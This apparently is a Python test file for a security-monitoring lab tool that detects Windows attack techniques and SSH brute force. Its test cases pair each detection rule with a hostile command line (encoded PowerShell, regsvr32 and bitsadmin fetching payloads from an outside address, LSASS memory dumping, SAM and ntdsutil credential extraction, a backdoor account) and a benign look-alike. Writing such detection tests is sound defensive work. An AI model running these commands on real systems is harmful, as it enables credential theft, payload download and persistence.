import contextlib
import hashlib
import io
import json
import tempfile
import unittest
import zipfile
from pathlib import Path

from soc_lab import cli, evaluate
from soc_lab.detect import detect_ssh, detect_windows
from soc_lab.events import read_ssh, read_windows, windows_event
from soc_lab.report import clean, markdown
from soc_lab.rules import RuleError, check_rule, load_rules, matches

ROOT = Path(__file__).resolve().parent.parent
RULES = load_rules(ROOT / "rules")
TIME = "2026-01-05T10:00:00.000Z"


def sysmon(event_id, **fields):
    return windows_event(dict(fields, SourceName="Microsoft-Windows-Sysmon", EventID=event_id,
                              Hostname="PC1.lab.local", TimeCreated=fields.get("TimeCreated", TIME)))


def security(event_id, **fields):
    return windows_event(dict(fields, SourceName="Microsoft-Windows-Security-Auditing",
                              EventID=event_id, Hostname="PC1.lab.local", TimeCreated=TIME))


def process(image, command, parent="C:\\Windows\\explorer.exe", **extra):
    return sysmon(1, Image="C:\\Windows\\System32\\" + image, CommandLine=command,
                  ParentImage=parent, **extra)


def fired(*events):
    return {alert["id"] for alert in detect_windows(list(events), RULES)}


def ssh(*lines):
    with tempfile.TemporaryDirectory() as folder:
        path = Path(folder) / "auth.log"
        path.write_text("\n".join(lines) + "\n", encoding="utf-8")
        return read_ssh(path)


def failed(address, user="root", when="10:00:00", day="Jan  5", known=True):
    return "%s %s srv sshd[1]: Failed password for %s%s from %s port 5000 ssh2" % (
        day, when, "" if known else "invalid user ", user, address)


class WindowsRules(unittest.TestCase):
    """Each rule must fire on the attack and stay quiet on a normal look-alike."""

    CASES = [
        ("WIN-101", process("powershell.exe", "powershell -nop -enc " + "QQBC" * 20),
         process("powershell.exe", "powershell -ExecutionPolicy Bypass -File backup.ps1")),
        ("WIN-102", process("powershell.exe", "powershell", "C:\\Windows\\System32\\wscript.exe"),
         process("notepad.exe", "notepad", "C:\\Windows\\System32\\wscript.exe")),
        ("WIN-103", process("mshta.exe", 'mshta vbscript:Execute("x")'),
         process("mshta.exe", "mshta C:\\apps\\intranet.hta")),
        ("WIN-104", process("regsvr32.exe", "regsvr32 /s /n /u /i:http://198.51.100.7/a.sct scrobj.dll"),
         process("regsvr32.exe", "regsvr32 /s C:\\apps\\driver.dll")),
        ("WIN-105", process("cmstp.exe", "cmstp.exe /s C:\\x.inf /au"),
         process("cmstp.exe", "cmstp.exe C:\\x.inf")),
        ("WIN-106", process("bitsadmin.exe", "bitsadmin /transfer j http://198.51.100.7/a C:\\a"),
         process("bitsadmin.exe", "bitsadmin /list")),
        ("WIN-107", process("netsh.exe", "netsh advfirewall firewall add rule name=x action=allow dir=in"),
         process("netsh.exe", "netsh advfirewall show allprofiles")),
        ("WIN-108", process("cmd.exe", "cmd", "C:\\Windows\\System32\\fodhelper.exe"),
         process("cmd.exe", "cmd")),
        ("WIN-109", windows_event({"SourceName": "Microsoft-Windows-Eventlog", "EventID": 1102}),
         security(4688, NewProcessName="C:\\a.exe")),
        ("WIN-201", sysmon(10, SourceImage="C:\\x.exe", TargetImage="C:\\Windows\\System32\\lsass.exe", GrantedAccess="0x1010"),
         sysmon(10, SourceImage="C:\\x.exe", TargetImage="C:\\Windows\\System32\\lsass.exe", GrantedAccess="0x1000")),
        ("WIN-202", sysmon(11, Image="C:\\x.exe", TargetFilename="C:\\Temp\\lsass.DMP"),
         sysmon(11, Image="C:\\x.exe", TargetFilename="C:\\Temp\\chrome.dmp")),
        ("WIN-203", process("rundll32.exe", "rundll32 C:\\windows\\System32\\comsvcs.dll MiniDump 756 x.dmp full"),
         process("rundll32.exe", "rundll32 shell32.dll,Control_RunDLL")),
        ("WIN-204", process("reg.exe", "reg.exe save HKLM\\sam sam"),
         process("reg.exe", "reg.exe save HKLM\\software\\app app")),
        ("WIN-205", process("ntdsutil.exe", 'ntdsutil "ac i ntds" "ifm"'),
         process("ntdsutil.exe", "ntdsutil help")),
        ("WIN-206", security(4662, SubjectUserName="sam", Properties="{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"),
         security(4662, SubjectUserName="DC01$", Properties="{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}")),
        ("WIN-301", process("schtasks.exe", "schtasks /create /tn x /tr powershell.exe"),
         process("schtasks.exe", "schtasks /create /tn backup /tr C:\\apps\\backup.exe")),
        ("WIN-302", sysmon(13, Image="C:\\x.exe", TargetObject="HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Up", Details="powershell -c x"),
         sysmon(13, Image="C:\\x.exe", TargetObject="HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Up", Details="C:\\Program Files\\App\\app.exe")),
        ("WIN-303", sysmon(13, Image="C:\\x.exe", TargetObject="HKU\\S-1\\Environment\\UserInitMprLogonScript", Details="a.bat"),
         sysmon(13, Image="C:\\x.exe", TargetObject="HKU\\S-1\\Environment\\Path", Details="a.bat")),
        ("WIN-304", sysmon(13, Image="C:\\x.exe", TargetObject="HKLM\\System\\CurrentControlSet\\Services\\Fax\\ImagePath", Details="powershell -c x"),
         sysmon(13, Image="C:\\x.exe", TargetObject="HKLM\\System\\CurrentControlSet\\Services\\Fax\\ImagePath", Details="C:\\Windows\\fxssvc.exe")),
        ("WIN-305", process("cmd.exe", "cmd /c x", "C:\\Windows\\System32\\services.exe"),
         process("svchost.exe", "svchost -k netsvcs", "C:\\Windows\\System32\\services.exe")),
        ("WIN-306", sysmon(13, Image="C:\\x.exe", TargetObject="HKU\\S-1_Classes\\ms-settings\\Shell\\Open\\command\\(Default)", Details="x"),
         sysmon(13, Image="C:\\x.exe", TargetObject="HKU\\S-1_Classes\\txtfile\\Shell\\Open\\command\\(Default)", Details="x")),
        ("WIN-307", process("net.exe", "net user backdoor x /add"),
         process("net.exe", "net use z: \\\\server\\share")),
        ("WIN-308", process("wmic.exe", 'wmic /node:PC2 process call create "x"'),
         process("wmic.exe", "wmic os get version")),
        ("WIN-309", process("cmd.exe", "cmd /c x", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe"),
         process("msiexec.exe", "msiexec /i a.msi", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe")),
        ("WIN-310", process("net.exe", "net user"), process("net.exe", "net start")),
    ]

    def test_fires_on_attack_and_not_on_look_alike(self):
        for rule_id, attack, normal in self.CASES:
            with self.subTest(rule_id):
                self.assertIn(rule_id, fired(attack))
                self.assertNotIn(rule_id, fired(normal))

    def test_every_rule_has_a_case(self):
        self.assertEqual({rule["id"] for rule in RULES}, {case[0] for case in self.CASES})


class WindowsAlerts(unittest.TestCase):
    def test_sysmon_and_security_copies_make_one_alert(self):
        command = "reg.exe save HKLM\\sam sam"
        copy = security(4688, NewProcessName="C:\\Windows\\System32\\reg.exe", CommandLine=command)
        alerts = detect_windows([process("reg.exe", command), copy], RULES)
        self.assertEqual([(alert["id"], alert["count"]) for alert in alerts], [("WIN-204", 2)])

    def test_ancestry_follows_parents_and_survives_a_loop(self):
        first = process("cmd.exe", "cmd", ProcessGuid="A", ParentProcessGuid="B")
        second = process("reg.exe", "reg save HKLM\\sam x", "C:\\Windows\\System32\\cmd.exe",
                         ProcessGuid="B", ParentProcessGuid="A")
        chain = detect_windows([first, second], RULES)[0]["ancestry"]
        self.assertTrue(chain.endswith("cmd.exe > reg.exe"), chain)

    def test_sources_share_one_clock(self):
        one = sysmon(1, UtcTime="2026-01-05 14:00:00.000")
        self.assertEqual(one["time"], security(4688)["time"])


class SshAlerts(unittest.TestCase):
    def ids(self, *lines):
        return [alert["id"] for alert in detect_ssh(ssh(*lines)[0])]

    def test_brute_force_needs_ten_in_ten_minutes(self):
        fast = [failed("198.51.100.7", when="10:00:%02d" % n) for n in range(10)]
        slow = [failed("198.51.100.7", when="%02d:%02d:00" % (n // 2, n % 2 * 30)) for n in range(20)]
        self.assertEqual(self.ids(*fast), ["SSH-001"])
        self.assertEqual(self.ids(*fast[:9]), [])
        self.assertEqual(self.ids(*slow), [])

    def test_newer_openssh_process_name_is_read(self):
        lines = [failed("198.51.100.7", when="10:00:%02d" % n) for n in range(10)]
        self.assertEqual(self.ids(*[line.replace("sshd[", "sshd-session[") for line in lines]), ["SSH-001"])

    def test_repeated_message_counts_every_failure(self):
        line = ("Jan  5 10:00:00 srv sshd[1]: message repeated 12 times: "
                "[ Failed password for root from 198.51.100.7 port 5000 ssh2]")
        self.assertEqual(self.ids(line), ["SSH-001"])

    def test_username_list(self):
        self.assertEqual(self.ids(*[failed("198.51.100.7", "u%d" % n, known=False) for n in range(5)]),
                         ["SSH-002"])

    def test_success_after_failures_is_high_and_clean_login_is_low(self):
        good = "Jan  5 10:01:00 srv sshd[1]: Accepted password for ada from 198.51.100.7 port 1 ssh2"
        self.assertEqual(self.ids(failed("198.51.100.7"), failed("198.51.100.7"),
                                  failed("198.51.100.7"), good), ["SSH-003"])
        self.assertEqual(self.ids(good), ["SSH-004"])

    def test_username_cannot_fake_the_source_address(self):
        trick = "root from 203.0.113.9 port 22 ssh2"
        logins, _, _ = ssh(failed("198.51.100.7", trick, known=False))
        self.assertEqual((logins[0]["address"], logins[0]["user"]), ("198.51.100.7", trick))

    def test_new_year_keeps_order(self):
        logins, _, bad = ssh(failed("198.51.100.7", when="23:59:59", day="Dec 31"),
                             failed("198.51.100.7", when="00:00:01", day="Jan  1"), "not a log line")
        self.assertEqual(bad, 1)
        self.assertEqual((logins[1]["time"] - logins[0]["time"]).total_seconds(), 2)


class RuleChecks(unittest.TestCase):
    def rule(self, **changes):
        return dict(RULES[0], **changes)

    def test_bad_rules_are_refused(self):
        for changes in ({"level": "urgent"}, {"attack": ["1059"]}, {"why": ""},
                        {"match": {"Image|contain": "x"}}, {"match": {"Image|re": "("}}):
            with self.subTest(changes), self.assertRaises(RuleError):
                check_rule(self.rule(**changes))

    def test_missing_field_does_not_match(self):
        self.assertFalse(matches(self.rule(match={"Nope|contains": ""}), process("a.exe", "a")))


class Files(unittest.TestCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.folder = Path(folder.name)

    def test_damaged_lines_are_counted_not_fatal(self):
        path = self.folder / "events.zip"
        good = {"SourceName": "Microsoft-Windows-Sysmon", "EventID": 1, "CommandLine": "x"}
        with zipfile.ZipFile(path, "w") as archive:
            archive.writestr("a.json", json.dumps(good) + "\n{broken\n[1]\n\n")
        events, total, bad = read_windows(path)
        self.assertEqual((len(events), total, bad), (1, 3, 2))

    def test_scan_saves_a_report(self):
        log, report = self.folder / "auth.log", self.folder / "out.md"
        log.write_text("\n".join(failed("198.51.100.7") for _ in range(10)))
        with contextlib.redirect_stdout(io.StringIO()) as printed:
            self.assertEqual(cli.main(["scan", str(log), "-o", str(report)]), 0)
        self.assertIn("SSH-001", printed.getvalue())
        self.assertIn("198.51.100.7: 10 failed passwords", report.read_text())

    def test_missing_file_gives_a_message(self):
        with contextlib.redirect_stderr(io.StringIO()) as printed:
            self.assertEqual(cli.main(["scan", str(self.folder / "none.log")]), 1)
        self.assertIn("[!]", printed.getvalue())

    def test_changed_download_is_refused(self):
        source = self.folder / "source.log"
        source.write_text("changed")
        dataset = {"name": "x", "url": source.as_uri(), "sha256": hashlib.sha256(b"original").hexdigest()}
        results = evaluate.fetch([dataset], self.folder / "data")
        self.assertFalse(results[0][2])
        self.assertEqual(list((self.folder / "data").iterdir()), [])

    def test_log_text_cannot_break_the_report(self):
        self.assertEqual(clean("a\x1b[31m`b`\n"), "a [31m'b' ")
        alert = detect_windows([process("reg.exe", "reg save HKLM\\sam `\n# Fake heading")], RULES)
        self.assertNotIn("\n# Fake", markdown(alert, []))


if __name__ == "__main__":
    unittest.main()
